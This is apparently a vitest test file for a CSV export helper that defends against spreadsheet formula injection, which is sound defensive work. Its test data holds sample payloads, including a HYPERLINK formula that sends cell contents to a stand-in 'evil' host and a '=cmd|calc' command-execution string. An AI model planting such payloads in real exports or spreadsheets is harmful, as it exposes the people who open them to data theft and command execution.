// SPDX-License-Identifier: AGPL-3.0-only
// SPDX-FileCopyrightText: 2026 Anhui Reallysec Information Technology Ltd.
import { describe, it, expect } from 'vitest'

import { csvCell, csvRow } from '../../server/lib/csv'
import { metricsToCsv } from '../../server/services/report-metrics'

/**
 * CSV 公式注入防护（server/lib/csv.ts）。
 * 工单标题、分类多半来自告警，外部可控；导出后用 Excel 打开时以 = + - @ 制表符 回车
 * 开头的单元格会被当公式执行。所有 CSV 导出都走同一个 csvCell，这里钉住它的行为。
 */

describe('csvCell', () => {
  it.each(['=HYPERLINK("http://evil/?"&A1,"x")', '+1+1', '-2+3', '@SUM(A1)', '\tcmd', '\rcmd'])(
    '以危险字符开头的文本前缀单引号：%j',
    (v) => {
      const out = csvCell(v)
      // 去掉外层引号包裹后，首字符必须是单引号
      const inner = out.startsWith('"') ? out.slice(1, -1).replace(/""/g, '"') : out
      expect(inner.startsWith("'")).toBe(true)
      expect(inner.slice(1)).toBe(v)
    }
  )

  it('普通文本、空值不变', () => {
    expect(csvCell('钓鱼邮件')).toBe('钓鱼邮件')
    expect(csvCell(null)).toBe('')
    expect(csvCell(undefined)).toBe('')
    expect(csvCell('a=b')).toBe('a=b')
  })

  it('数值不加前缀（服务端聚合出的数字不是公式，负数加引号会变成文本）', () => {
    expect(csvCell(-5)).toBe('-5')
    expect(csvCell(66.67)).toBe('66.67')
  })

  it('结构转义仍然生效：逗号、引号、换行', () => {
    expect(csvCell('a,b')).toBe('"a,b"')
    expect(csvCell('say "hi"')).toBe('"say ""hi"""')
    expect(csvCell('l1\nl2')).toBe('"l1\nl2"')
    // 公式 + 逗号：先前缀再包裹
    expect(csvCell('=1,2')).toBe(`"'=1,2"`)
  })

  it('csvRow 逐格转义后逗号拼接', () => {
    expect(csvRow(['TKT-1', '=cmd|calc', 3])).toBe("TKT-1,'=cmd|calc,3")
  })
})

describe('metricsToCsv 用同一个 csvCell', () => {
  it('来自告警的分类名被中和', () => {
    const csv = metricsToCsv(
      'weekly',
      {
        period: { start: 's', end: 'e' },
        tickets: {
          totalCreated: 1,
          totalResolved: 0,
          totalClosed: 0,
          byPriority: {},
          byStatus: {},
          avgResolutionMinutes: 0,
          slaComplianceRate: 100,
          topCategories: [{ category: '=HYPERLINK("http://evil")', count: 1 }],
        },
        alerts: { totalReceived: 0, bySeverity: {} },
      } as never,
      '2026-01-01T00:00:00.000Z'
    )
    const line = csv.split('\n').find((l) => l.startsWith('Top Categories'))
    expect(line).toBe(`Top Categories,"'=HYPERLINK(""http://evil"")",1`)
  })
})
